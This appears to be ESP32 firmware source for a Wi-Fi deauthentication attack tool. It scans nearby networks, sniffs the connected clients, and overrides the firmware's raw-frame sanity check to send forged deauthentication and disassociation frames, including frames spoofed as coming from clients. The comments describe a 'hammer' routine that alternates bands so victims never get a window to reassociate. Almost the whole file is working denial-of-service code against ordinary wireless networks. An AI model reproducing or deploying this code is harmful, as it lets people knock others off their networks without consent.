#include "deauth.h"

extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
	if (arg == 31337) return 1;
	else return 0;
}

namespace deauth_mod {
	static ScanResult results[MAX_APS];
	static size_t result_count = 0;
	static ClientResult clients[MAX_CLIENTS];
	static size_t clients_count = 0;
	static const uint8_t *target_bssid = nullptr;
	static bool scanning = false;
	static bool active_mode = false;
	static uint32_t last_probe_ms = 0;

	// diagnostics: raw frame counts seen by the promiscuous callback
	static uint32_t dbg_rx_total = 0;
	static uint32_t dbg_rx_data  = 0;
	static uint32_t dbg_rx_probe = 0;
	// diagnostics: raw TX results from send_deauth_hop
	static uint32_t hop_tx_ok   = 0;
	static uint32_t hop_tx_fail = 0;

	static uint8_t find_channel(const uint8_t *bssid) {
		for (size_t i = 0; i < result_count; i++) {
			if (memcmp(results[i].bssid, bssid, 6) == 0) return results[i].channel;
		}
		return 0;
	}

	static const char* find_ssid(const uint8_t *bssid) {
		for (size_t i = 0; i < result_count; i++) {
			if (memcmp(results[i].bssid, bssid, 6) == 0) return results[i].ssid;
		}
		return nullptr;
	}

	// True if this Probe Request is a *directed* probe for the target network
	// (SSID IE matches). Wildcard probes (len 0) match everyone -> ignored.
	// This is what a kicked client emits while trying to reconnect.
	static bool probe_matches_target(const uint8_t *frame) {
		const char *want = find_ssid(target_bssid);
		if (!want) return false;
		size_t want_len = strlen(want);
		if (want_len == 0) return false;
		size_t off = 24;  // fixed mgmt header
		for (int guard = 0; guard < 8; guard++) {
			uint8_t id  = frame[off];
			uint8_t len = frame[off + 1];
			if (id == 0) {   // SSID IE (required first in a probe request)
				if (len == 0) return false;
				return len == want_len && memcmp(frame + off + 2, want, len) == 0;
			}
			off += 2 + len;
		}
		return false;
	}

	static const char* auth_str(uint8_t m) {
		switch(m) {
			case WIFI_AUTH_OPEN:            return "OPEN";
			case WIFI_AUTH_WEP:             return "WEP";
			case WIFI_AUTH_WPA_PSK:         return "WPA";
			case WIFI_AUTH_WPA2_PSK:        return "WPA2";
			case WIFI_AUTH_WPA_WPA2_PSK:    return "WPA/WPA2";
			case WIFI_AUTH_WPA2_ENTERPRISE: return "WPA-ENT";
			case WIFI_AUTH_WPA3_PSK:        return "WPA3";
			case WIFI_AUTH_WPA2_WPA3_PSK:   return "WPA2/WPA3";
			case WIFI_AUTH_WAPI_PSK:        return "WAPI";
			case WIFI_AUTH_OWE:             return "OWE";
			default:                        return "?";
		}
	}

	static bool pmf_risk(uint8_t m) {
		return m == WIFI_AUTH_WPA3_PSK || m == WIFI_AUTH_WPA2_WPA3_PSK ||
			m == WIFI_AUTH_WPA3_ENT_192 || m == WIFI_AUTH_OWE;
	}

	static String mac_str(const uint8_t *m) {
		char b[18];
		snprintf(b, sizeof b, "%02X:%02X:%02X:%02X:%02X:%02X", m[0], m[1], m[2], m[3], m[4], m[5]);
		return String(b);
	}

	esp_err_t wifi_scan_init() {
		esp_err_t err;
		err = nvs_flash_init();
		if (err == ESP_ERR_NVS_NO_FREE_PAGES || err == ESP_ERR_NVS_NEW_VERSION_FOUND) {
			err = nvs_flash_erase();
			if (err != ESP_OK) return err;
			err = nvs_flash_init();
		}
		if (err != ESP_OK) return err;
		err = esp_netif_init();
		if (err != ESP_OK) return err;
		err = esp_event_loop_create_default();
		if (err != ESP_OK) return err;
		esp_netif_create_default_wifi_sta();
		wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
		err = esp_wifi_init(&cfg);
		if (err != ESP_OK) return err;
		err = esp_wifi_set_mode(WIFI_MODE_STA);
		if (err != ESP_OK) return err;
		err = esp_wifi_start();
		if (err != ESP_OK) return err;
		return ESP_OK;
	}

	size_t ap_count() { return result_count; }

	const ScanResult* AP(size_t i) { return i < result_count ? &results[i] : nullptr; }

	esp_err_t scan_networks() {
		static wifi_ap_record_t recs[MAX_APS];
		result_count = 0;
		esp_err_t err;
		err = esp_wifi_set_promiscuous(false);
		if (err != ESP_OK) return err;
		err = esp_wifi_set_country_code("US", true);
		if (err != ESP_OK) return err;
		err = esp_wifi_set_band_mode(WIFI_BAND_MODE_AUTO);
		if (err != ESP_OK) return err;
		wifi_scan_config_t sc = {};
		sc.ssid        = nullptr;
		sc.bssid       = nullptr;
		sc.channel     = 0;
		sc.show_hidden = true;
		sc.scan_type   = WIFI_SCAN_TYPE_ACTIVE;
		sc.scan_time.active.min = 80;
		sc.scan_time.active.max = 300;
		err = esp_wifi_scan_start(&sc, true);
		if (err != ESP_OK) return err;
		uint16_t n = MAX_APS;
		err = esp_wifi_scan_get_ap_records(&n, recs);
		if (err != ESP_OK) return err;
		if (n > MAX_APS) n = MAX_APS;
		for (uint16_t i = 0; i < n; i++) {
			memcpy(results[i].bssid, recs[i].bssid, 6);
			results[i].channel = recs[i].primary;
			results[i].rssi    = recs[i].rssi;
			results[i].auth    = recs[i].authmode;
			strncpy(results[i].ssid, (const char *)recs[i].ssid, 32);
			results[i].ssid[32] = 0;
			if (!results[i].ssid[0]) strcpy(results[i].ssid, "<hidden>");
		}
		result_count = n;
		return ESP_OK;
	}

	void serial_print_scan() {
		Serial.printf("--- %u APs ---\n", (unsigned)result_count);
		for (size_t i = 0; i < result_count; i++) {
			const ScanResult &r = results[i];
			Serial.printf("%2u %-17s ch=%-3u %s rssi=%-4d %-8s %s%s\n",
					(unsigned)i,
					mac_str(r.bssid).c_str(),
					r.channel,
					r.channel <= 14 ? "2.4G" : "5G  ",
					r.rssi,
					auth_str(r.auth),
					r.ssid,
					pmf_risk(r.auth) ? "  [PMF]" : "");
		}
		Serial.println("--- end ---");
	}

	static void client_add(const uint8_t *mac, uint8_t channel, int8_t rssi) {
		if (!mac) return;
		if (mac[0] & 0x01) return;                 // multicast/broadcast
		if (target_bssid && memcmp(mac, target_bssid, 6) == 0) return;
		uint32_t now = millis();
		for (size_t i = 0; i < clients_count; i++) {
			if (memcmp(clients[i].mac, mac, 6) == 0) {
				clients[i].channel = channel;
				clients[i].rssi = rssi;
				clients[i].last_seen_ms = now;
				return;
			}
		}
		if (clients_count < MAX_CLIENTS) {
			memcpy(clients[clients_count].mac, mac, 6);
			clients[clients_count].channel = channel;
			clients[clients_count].rssi = rssi;
			clients[clients_count].last_seen_ms = now;
			clients_count++;
		}
	}

	static void promisc_rx_cb(void *buf, wifi_promiscuous_pkt_type_t type) {
		if (!scanning || !target_bssid) return;
		wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t *)buf;
		const wifi_pkt_rx_ctrl_t &ctrl = pkt->rx_ctrl;
		const uint8_t *frame = pkt->payload;
		uint8_t fc = frame[0];
		uint8_t type_val = (fc >> 2) & 0x03;
		uint8_t subtype = (fc >> 4) & 0x0f;
		dbg_rx_total++;

		// Directed Probe Requests for our target SSID: this is what a kicked
		// client emits while scrambling to reconnect. Harvest in any mode.
		// (Probe *responses* are sent by the AP itself, which client_add filters out.)
		if (type_val == 0 && subtype == 4 && probe_matches_target(frame)) {
			dbg_rx_probe++;
			client_add(frame + 10, ctrl.channel, ctrl.rssi);
			return;
		}

		if (type != WIFI_PKT_DATA) return;
		if (type_val != 2) return;
		dbg_rx_data++;
		uint8_t to_ds  = fc & 0x01;
		uint8_t from_ds = (fc >> 1) & 0x01;
		const uint8_t *addr1 = frame + 4;
		const uint8_t *addr2 = frame + 10;
		if (to_ds == 1 && from_ds == 0) {
			// client -> AP: addr1 = BSSID, addr2 = client
			// (addr3 is the remote endpoint, NOT the BSSID)
			if (memcmp(addr1, target_bssid, 6) == 0) client_add(addr2, ctrl.channel, ctrl.rssi);
		} else if (to_ds == 0 && from_ds == 1) {
			// AP -> client: addr1 = client, addr2 = BSSID
			if (memcmp(addr2, target_bssid, 6) == 0) client_add(addr1, ctrl.channel, ctrl.rssi);
		}
		// ToDS+FromDS (4-addr / WDS): skip
	}

	// Build and send a broadcast 802.11 Probe Request on the current channel.
	static void send_probe_request() {
		uint8_t frame[36];
		size_t len = 0;

		frame[len++] = 0x40;   // Mgmt, Probe Request
		frame[len++] = 0x00;
		frame[len++] = 0x00;
		frame[len++] = 0x00;
		memset(frame + len, 0xff, 6); len += 6;  // DA = broadcast
		memset(frame + len, 0x00, 6); len += 6;  // SA
		memset(frame + len, 0xff, 6); len += 6;  // BSSID = broadcast
		frame[len++] = 0x00;
		frame[len++] = 0x00;
		frame[len++] = 0x00;   // SSID IE (broadcast)
		frame[len++] = 0x00;

		esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false);
	}

	esp_err_t passiveClientScan(const uint8_t *bssid, uint32_t duration_ms) {
		if (!bssid) return ESP_ERR_INVALID_ARG;
		esp_err_t err;
		err = esp_wifi_set_promiscuous(false);
		if (err != ESP_OK) return err;
		uint8_t channel = find_channel(bssid);
		if (channel == 0) return ESP_ERR_NOT_FOUND;
		err = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
		if (err != ESP_OK) return err;
		clients_count = 0;
		target_bssid = bssid;
		active_mode = false;
		dbg_rx_total = dbg_rx_data = dbg_rx_probe = 0;
		scanning = true;
		err = esp_wifi_set_promiscuous_rx_cb(reinterpret_cast<wifi_promiscuous_cb_t>(promisc_rx_cb));
		if (err != ESP_OK) { scanning = false; target_bssid = nullptr; return err; }
		err = esp_wifi_set_promiscuous(true);
		if (err != ESP_OK) { scanning = false; target_bssid = nullptr; return err; }
		uint32_t start = millis();
		while (millis() - start < duration_ms) {
			delay(50);
		}
		err = esp_wifi_set_promiscuous(false);
		scanning = false;
		target_bssid = nullptr;
		return err;
	}

	esp_err_t activeClientScan(const uint8_t *bssid, uint32_t duration_ms) {
		if (!bssid) return ESP_ERR_INVALID_ARG;
		esp_err_t err;
		err = esp_wifi_set_promiscuous(false);
		if (err != ESP_OK) return err;
		uint8_t channel = find_channel(bssid);
		if (channel == 0) return ESP_ERR_NOT_FOUND;
		err = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
		if (err != ESP_OK) return err;
		clients_count = 0;
		target_bssid = bssid;
		active_mode = true;
		last_probe_ms = 0;
		dbg_rx_total = dbg_rx_data = dbg_rx_probe = 0;
		scanning = true;
		err = esp_wifi_set_promiscuous_rx_cb(reinterpret_cast<wifi_promiscuous_cb_t>(promisc_rx_cb));
		if (err != ESP_OK) { scanning = false; target_bssid = nullptr; return err; }
		err = esp_wifi_set_promiscuous(true);
		if (err != ESP_OK) { scanning = false; target_bssid = nullptr; return err; }
		uint32_t start = millis();
		while (millis() - start < duration_ms) {
			if (millis() - last_probe_ms >= 500) {
				last_probe_ms = millis();
				send_probe_request();
			}
			delay(50);
		}
		err = esp_wifi_set_promiscuous(false);
		scanning = false;
		active_mode = false;
		target_bssid = nullptr;
		return err;
	}

	// Rotating 12-bit sequence number: frames with a stale/fixed seq-ctl can be
	// dropped by the client's duplicate-detection.
	static uint16_t g_deauth_seq = 0x0AB0;

	static void build_deauth_frame(uint8_t *frame, size_t &len, uint8_t subtype, const uint8_t *addr1, const uint8_t *addr2, const uint8_t *bssid, uint16_t reason) {
		len = 0;
		// Frame Control: Management (type 0). subtype: 0xC0 = Deauth,
		// 0xA0 = Disassociation. Same fixed body: 2-byte reason code.
		frame[len++] = subtype;
		frame[len++] = 0x00;
		// Duration
		frame[len++] = 0x00;
		frame[len++] = 0x00;
		// Addr1: DA
		memcpy(frame + len, addr1, 6); len += 6;
		// Addr2: SA
		memcpy(frame + len, addr2, 6); len += 6;
		// Addr3: BSSID
		memcpy(frame + len, bssid, 6); len += 6;
		// Seq-ctl (12-bit sequence, 4-bit fragment)
		frame[len++] = g_deauth_seq & 0xFF;
		frame[len++] = (g_deauth_seq >> 8) & 0xFF;
		// Reason code (2 bytes, little-endian)
		frame[len++] = reason & 0xFF;
		frame[len++] = (reason >> 8) & 0xFF;
		g_deauth_seq = (g_deauth_seq + 1) & 0x0FFF;
	}

	esp_err_t send_deauth_burst(const uint8_t *mac, const uint8_t *bssid, uint16_t reason, int count, uint32_t interval_ms) {
		if (!bssid) return ESP_ERR_INVALID_ARG;
		esp_err_t err = esp_wifi_set_promiscuous(false);
		if (err != ESP_OK) return err;

		uint8_t frame[26];
		size_t len;
		uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
		if (mac) memcpy(broadcast, mac, sizeof(broadcast));
		build_deauth_frame(frame, len, 0xC0, broadcast, bssid, bssid, reason);

		uint8_t channel = find_channel(bssid);
		if (channel == 0) return ESP_ERR_NOT_FOUND;
		Serial.printf("[+] Sending burst on channel: %d\n", channel);
		err = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
		if (err != ESP_OK) return err;

		for (int i = 0; i < count; i++) {
			esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false);
			Serial.printf("\r\t\\__ sent: %d", i+1);
			if (interval_ms > 0) delay(interval_ms);
		}
		return ESP_OK;
	}

	// Rapid per-visit hammer for one band: broadcast + unicast AP->client +
	// spoofed client->AP, no long inter-frame delay. Meant to be called in a
	// tight loop alternating bands, so neither band ever gets a clean window
	// long enough for the client to complete (re)association + 4-way handshake.
	esp_err_t send_deauth_hop(const uint8_t *bssid, const uint8_t *client_macs, size_t n_clients, uint16_t reason, int reps) {
		if (!bssid) return ESP_ERR_INVALID_ARG;
		esp_err_t err = esp_wifi_set_promiscuous(false);
		if (err != ESP_OK) return err;
		uint8_t channel = find_channel(bssid);
		if (channel == 0) return ESP_ERR_NOT_FOUND;
		err = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
		if (err != ESP_OK) return err;
		// CRITICAL: a 2.4<->5GHz retune takes a few ms to settle on the C5.
		// Transmitting immediately after the call returns can send the frame
		// on the wrong band (or drop it) with a silent ESP_OK.
		delay(5);

		static const uint8_t bc[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
		uint8_t frame[26];
		size_t len;
		for (int r = 0; r < reps; r++) {
			// Alternate Deauth (0xC0, wipes auth state) and Disassociation
			// (0xA0, forces a full re-auth dance) -- the combo keeps clients
			// stuck in their slowest reconnect path.
			uint8_t subtype = (r & 1) ? 0xA0 : 0xC0;
			// broadcast AP -> everyone (kept as fallback, many stacks drop these)
			build_deauth_frame(frame, len, subtype, bc, bssid, bssid, reason);
			esp_err_t tx = esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false);
			if (tx == ESP_OK) hop_tx_ok++; else hop_tx_fail++;
			for (size_t c = 0; c < n_clients && client_macs; c++) {
				const uint8_t *cm = client_macs + (c * 6);
				// unicast AP -> client: the one modern clients actually honour
				build_deauth_frame(frame, len, subtype, cm, bssid, bssid, reason);
				tx = esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false);
				if (tx == ESP_OK) hop_tx_ok++; else hop_tx_fail++;
				// spoofed client -> AP: makes the AP drop the session/PTK too
				build_deauth_frame(frame, len, subtype, bssid, cm, bssid, reason);
				tx = esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false);
				if (tx == ESP_OK) hop_tx_ok++; else hop_tx_fail++;
			}
			// At 1 Mbps a frame is ~300us of airtime; a 200us pause lets the
			// TX queue drain without giving the client a meaningful gap.
			delayMicroseconds(200);
		}
		return ESP_OK;
	}

	void hop_stats(uint32_t &ok, uint32_t &fail) { ok = hop_tx_ok; fail = hop_tx_fail; }

	void last_scan_debug(ScanDebug &out) {
		out.rx_total = dbg_rx_total;
		out.rx_data  = dbg_rx_data;
		out.rx_probe = dbg_rx_probe;
	}

	size_t client_count() { return clients_count; }

	const ClientResult* client(size_t i) { return i < clients_count ? &clients[i] : nullptr; }

	void serial_print_clients() {
		Serial.printf("--- %u clients ---\n", (unsigned)clients_count);
		for (size_t i = 0; i < clients_count; i++) {
			const ClientResult &c = clients[i];
			Serial.printf("\t\\__ %2u %-17s ch=%-3u rssi=%-4d last_seen=%lu\n",
					(unsigned)i,
					mac_str(c.mac).c_str(),
					c.channel,
					c.rssi,
					(unsigned long)c.last_seen_ms);
		}
		Serial.println("--- end ---");
	}

	void clients_clear() {
		clients_count = 0;
		target_bssid = nullptr;
		scanning = false;
	}
}
